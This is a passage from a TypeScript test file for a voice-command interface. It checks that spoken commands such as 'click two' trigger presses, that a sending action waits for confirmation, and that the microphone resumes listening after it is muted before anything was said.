  const all = asks(); stage.settings.voiceSpeak = false; link.did.length = 0; await voice.handle("show numbers"); expect(voice.view.acts.at(-1)?.state).toBe("ok"); expect(link.did.some((x) => x.startsWith("draw"))).toBe(true);
  await voice.handle("click two"); expect(voice.view.acts.at(-1)).toMatchObject({ state: "ok" }); expect(link.did.some((x) => /press/.test(x) && /2/.test(x))).toBe(true);
  const send = voice.handle("click one"); await until(() => voice.view.k === "confirm"); expect(link.did.some((x) => /press/.test(x) && /1/.test(x))).toBe(false); voice.press("no"); await send; // it sends, so that is asked first expect(all.length).toBe(0); await voice.handle("hide numbers"); expect(all.length).toBe(0); voice.cancel();
});
test("the microphone turned off before anything was said: the sign stays, and a second click listens again", async () => {
  for (const stay of ["once", "follow", "always"] as const) {
    const p = ears(); stage.settings.voiceStay = stay; voice.key("tap"); await until(() => p.live()); voice.press("mic"); await until(() => !p.live()); expect(voice.view).toMatchObject({ k: "done", muted: true, rest: true });
    await settle(500); expect(p.live()).toBe(false); voice.press("mic"); await until(() => p.live()); expect(voice.view.k).toBe("listening"); expect(voice.view.muted).toBe(false); voice.cancel(); await settle(60); expect(voice.view.k).toBe("idle");
  }
});
